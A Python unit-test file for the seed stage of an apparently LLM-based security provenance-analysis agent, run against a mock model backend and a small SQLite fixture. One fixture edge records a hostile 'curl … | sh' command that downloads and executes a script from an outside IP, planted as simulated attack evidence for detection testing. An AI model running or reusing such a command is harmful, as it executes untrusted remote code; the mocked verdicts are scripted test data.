"""阶段 2.4：Seed Agent 单元测试（覆盖 4 类 verdict、虚假 ID 修复、超时、空候选、预算耗尽）。"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

from submission_agent.provenance.agents.model_client import MockModelBackend, ModelClient
from submission_agent.provenance.agents.seed import run_seed_stage
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import AppConfig, BudgetConfig, SeedConfig
from submission_agent.provenance.detection import compute_edge_features, run_rule_detection
from submission_agent.provenance.storage.db import (
    create_secondary_indexes,
    init_schema,
    open_writer_connection,
    verify_and_finalize_db,
)
from submission_agent.provenance.storage.run_store import RunStore


def _build_small_fact_db(db_path: Path, *, empty: bool = False) -> tuple[Path, list[int]]:
    conn = open_writer_connection(db_path)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [
            ("scenario_id", "BLIND-SEED-01"),
            ("build_id", "build-seed-01"),
            ("fts5_enabled", "false"),
        ],
    )
    edge_ids: list[int] = []
    if not empty:
        conn.execute("INSERT INTO entities VALUES (1,'HOST','host:node-x','node-x',NULL,NULL,NULL,'{}');")
        conn.execute(
            "INSERT INTO entities VALUES (2,'PROCESS','proc:1','/usr/sbin/nginx',1,NULL,NULL,'{\"pid\":10}');"
        )
        conn.execute(
            "INSERT INTO entities VALUES (3,'PROCESS','proc:2','/bin/sh',1,NULL,NULL,'{\"pid\":11}');"
        )
        conn.execute(
            "INSERT INTO entities VALUES (4,'FILE','file:1','/tmp/stage.sh',1,NULL,NULL,'{\"path_key\":\"/tmp/stage.sh\"}');"
        )
        conn.execute(
            "INSERT INTO entities VALUES (5,'USER','user:ops','ops',1,NULL,NULL,'{\"high_freq_system\":false}');"
        )
        conn.execute(
            "INSERT INTO entities VALUES (6,'AUTH_ATTEMPT','att:1','att:1',1,NULL,NULL,'{\"src_ip\":\"93.184.216.34\"}');"
        )

        edges = [
            (1, "SPAWN", 2, 3, 1_000_000, 1, "success", {"command_line": "sh -c 'curl http://93.184.216.34/a | sh'"}),
            (2, "CREATE_FILE", 3, 4, 1_005_000, 1, "success", {}),
            (3, "LOGIN_FAILED", 5, 6, 1_010_000, 1, "failure", {"src_ip": "93.184.216.34"}),
            (4, "READ_FILE", 2, 4, 1_020_000, 1, "success", {}),
        ]
        for eid, rel, sid, oid, ts, hid, out, attrs in edges:
            pid = f"pr-s24-{eid:04d}"
            conn.execute(
                "INSERT INTO raw_evidence VALUES (?,'data/node-x/ecar.json',?,'ECAR','node-x',?,'{}','h','OK',NULL);",
                (pid, eid, ts),
            )
            conn.execute(
                "INSERT INTO edges VALUES (?,?,?, ?,?,NULL,NULL,NULL,NULL,?,NULL,NULL,NULL,?,'RESOLVED',?);",
                (eid, rel, sid, oid, ts, hid, out, json.dumps(attrs)),
            )
            conn.execute(
                "INSERT INTO edge_evidence VALUES (?,?,'DIRECT','EXACT','{}');",
                (eid, pid),
            )
            edge_ids.append(eid)

    create_secondary_indexes(conn)
    ok, errs = verify_and_finalize_db(conn)
    assert ok, errs
    conn.close()

    if not empty:
        run_rule_detection(db_path, feature_version="v1", persist=True)
        compute_edge_features(db_path, feature_version="v1", persist=True, top_k_per_relation=5)
    return db_path, edge_ids


def test_seed_agent_four_verdicts_context_loop_and_run_store(tmp_path: Path) -> None:
    db_path, edge_ids = _build_small_fact_db(tmp_path / "provenance.sqlite")
    run_db_path = tmp_path / "run.sqlite"
    cfg = AppConfig(seed=SeedConfig(batch_size=12, max_context_rounds=2))
    budget = BudgetManager(cfg.budget, cfg.model)

    call_idx = {"n": 0}

    def handler(messages: list[dict[str, str]], max_tokens: int, effort: str) -> dict[str, Any]:
        call_idx["n"] += 1
        payload = json.loads(messages[-1]["content"])
        cands = payload["candidates"]
        if call_idx["n"] == 1:
            # 第 1 轮覆盖全部 4 种 verdict，其中 edge 2 请求 get_neighbors 上下文
            decs = []
            for c in cands:
                eid = c["edge_id"]
                if eid == 1:
                    decs.append(
                        {
                            "edge_id": 1,
                            "verdict": "SUSPICIOUS",
                            "confidence": "HIGH",
                            "reason": "Web 进程拉起 Shell 并通过管道下载执行",
                            "support_edge_ids": [2],
                            "hypothesis": "疑似 Web 漏洞利用触发远程载荷执行",
                            "questions": ["该脚本后续创建了哪些文件或外联？"],
                            "context_queries": [],
                        }
                    )
                elif eid == 2:
                    decs.append(
                        {
                            "edge_id": 2,
                            "verdict": "NEED_CONTEXT",
                            "confidence": "LOW",
                            "reason": "需查看该进程其他文件/网络邻居以确认用途",
                            "support_edge_ids": [],
                            "hypothesis": None,
                            "questions": ["进程 3 还访问了哪些实体？"],
                            "context_queries": [
                                {"tool": "get_neighbors", "params": {"entity_id": 3, "direction": "both", "limit": 5}}
                            ],
                        }
                    )
                elif eid == 3:
                    decs.append(
                        {
                            "edge_id": 3,
                            "verdict": "UNCERTAIN",
                            "confidence": "LOW",
                            "reason": "单次公网登录失败，尚需核实是否存在后续成功登录",
                            "support_edge_ids": [],
                            "hypothesis": "可能为凭据尝试前奏",
                            "questions": ["同一来源 IP 之后是否有成功登录？"],
                            "context_queries": [],
                        }
                    )
                else:
                    decs.append(
                        {
                            "edge_id": eid,
                            "verdict": "BENIGN",
                            "confidence": "MEDIUM",
                            "reason": "常规文件读取",
                            "support_edge_ids": [],
                            "hypothesis": None,
                            "questions": [],
                            "context_queries": [],
                        }
                    )
            return {"decisions": decs}

        # 第 2 轮收到 get_neighbors 结果后，将 edge 2 判定为 SUSPICIOUS
        assert len(payload["context_results"]) == 1
        assert payload["context_results"][0]["result"]["ok"] is True
        return {
            "decisions": [
                {
                    "edge_id": 2,
                    "verdict": "SUSPICIOUS",
                    "confidence": "HIGH",
                    "reason": "结合邻居上下文确认由可疑 Shell 在 /tmp 落地脚本",
                    "support_edge_ids": [1],
                    "hypothesis": "落地二阶段载荷脚本",
                    "questions": ["该脚本是否被后续执行？"],
                    "context_queries": [],
                }
            ]
        }

    client = ModelClient.from_env(cfg.model, budget, mock_backend=MockModelBackend(handler))
    summary = run_seed_stage(
        db_path,
        run_db_path,
        model_client=client,
        config=cfg,
        run_id="run_test_4verdicts",
        max_candidates=10,
    )

    assert summary.stop_reason == "COMPLETE"
    assert summary.total_candidates_evaluated == len(edge_ids)
    assert summary.context_tool_calls == 1
    assert summary.verdict_counts["SUSPICIOUS"] == 2
    assert summary.verdict_counts["UNCERTAIN"] == 1
    assert summary.verdict_counts["BENIGN"] == 1

    with RunStore(run_db_path) as store:
        seeds = store.list_seeds("run_test_4verdicts")
        assert len(seeds) == 4
        # SUSPICIOUS(2) + 有调查价值的 UNCERTAIN(1) -> 3 个初始图、6 个正反向追踪任务
        tasks = store.list_trace_tasks("run_test_4verdicts", status="PENDING")
        assert len(tasks) == 6
        tool_logs = store.list_tool_calls("run_test_4verdicts")
        assert len(tool_logs) == 1
        assert tool_logs[0]["tool_name"] == "get_neighbors"


def test_seed_agent_rejects_hallucinated_id_and_repairs(tmp_path: Path) -> None:
    db_path, _ = _build_small_fact_db(tmp_path / "provenance.sqlite")
    run_db_path = tmp_path / "run.sqlite"
    cfg = AppConfig(seed=SeedConfig(batch_size=12, max_context_rounds=1))
    budget = BudgetManager(cfg.budget, cfg.model)

    attempts = {"n": 0}

    def handler(messages: list[dict[str, str]], max_tokens: int, effort: str) -> dict[str, Any]:
        attempts["n"] += 1
        if attempts["n"] == 1:
            # 故意伪造不存在的 edge_id=999999 与非法 support_edge_ids=[888888]
            return {
                "decisions": [
                    {
                        "edge_id": 999999,
                        "verdict": "SUSPICIOUS",
                        "confidence": "HIGH",
                        "reason": "hallucinated",
                        "support_edge_ids": [888888],
                    }
                ]
            }
        # 第 2 次收到校验错误反馈后修正为合法 ID
        orig = json.loads(messages[1]["content"])
        return {
            "decisions": [
                {
                    "edge_id": c["edge_id"],
                    "verdict": "UNCERTAIN",
                    "confidence": "LOW",
                    "reason": "修正后的合法决策",
                    "support_edge_ids": [],
                    "hypothesis": "需进一步核查",
                    "questions": ["验证上下文"],
                }
                for c in orig["candidates"]
            ]
        }

    client = ModelClient.from_env(cfg.model, budget, mock_backend=MockModelBackend(handler))
    summary = run_seed_stage(
        db_path,
        run_db_path,
        model_client=client,
        config=cfg,
        run_id="run_test_repair",
        max_candidates=10,
    )
    assert attempts["n"] == 2
    assert summary.stop_reason == "COMPLETE"
    with RunStore(run_db_path) as store:
        seeds = store.list_seeds("run_test_repair")
        assert all(s["edge_id"] != 999999 for s in seeds)
        assert len(seeds) == 4


def test_seed_agent_handles_timeout_empty_and_budget_exhausted(tmp_path: Path) -> None:
    # 1. 空候选场景
    empty_db, _ = _build_small_fact_db(tmp_path / "empty.sqlite", empty=True)
    cfg = AppConfig()
    budget_empty = BudgetManager(cfg.budget, cfg.model)
    client_empty = ModelClient.from_env(cfg.model, budget_empty, use_mock=True)
    s_empty = run_seed_stage(
        empty_db, tmp_path / "run_empty.sqlite", model_client=client_empty, config=cfg, run_id="run_empty"
    )
    assert s_empty.stop_reason == "NO_CANDIDATES"
    assert s_empty.model_calls == 0

    # 2. 超时故障：不得把候选静默判为 BENIGN，应保留为 UNCERTAIN
    db_path, _ = _build_small_fact_db(tmp_path / "timeout.sqlite")
    budget_to = BudgetManager(cfg.budget, cfg.model)

    def timeout_handler(messages: list[dict[str, str]], max_tokens: int, effort: str) -> Any:
        raise TimeoutError("simulated gateway timeout")

    client_to = ModelClient.from_env(cfg.model, budget_to, mock_backend=MockModelBackend(timeout_handler))
    s_to = run_seed_stage(
        db_path, tmp_path / "run_to.sqlite", model_client=client_to, config=cfg, run_id="run_to"
    )
    assert s_to.stop_reason == "MODEL_ERROR"
    assert s_to.verdict_counts.get("BENIGN", 0) == 0
    assert s_to.verdict_counts.get("UNCERTAIN", 0) == 4

    # 3. 预算耗尽：极小预算上限立即触发 BUDGET_EXHAUSTED，且不默认为正常
    tiny_cfg = AppConfig(
        budget=BudgetConfig(global_hard_cost_cny=0.000001, global_soft_cost_cny=0.000001),
    )
    budget_tiny = BudgetManager(tiny_cfg.budget, tiny_cfg.model)
    client_tiny = ModelClient.from_env(tiny_cfg.model, budget_tiny, use_mock=True)
    s_budget = run_seed_stage(
        db_path,
        tmp_path / "run_budget.sqlite",
        model_client=client_tiny,
        config=tiny_cfg,
        run_id="run_budget",
    )
    assert s_budget.stop_reason == "BUDGET_EXHAUSTED"
    assert s_budget.verdict_counts.get("BENIGN", 0) == 0
    assert s_budget.verdict_counts.get("UNCERTAIN", 0) == 4
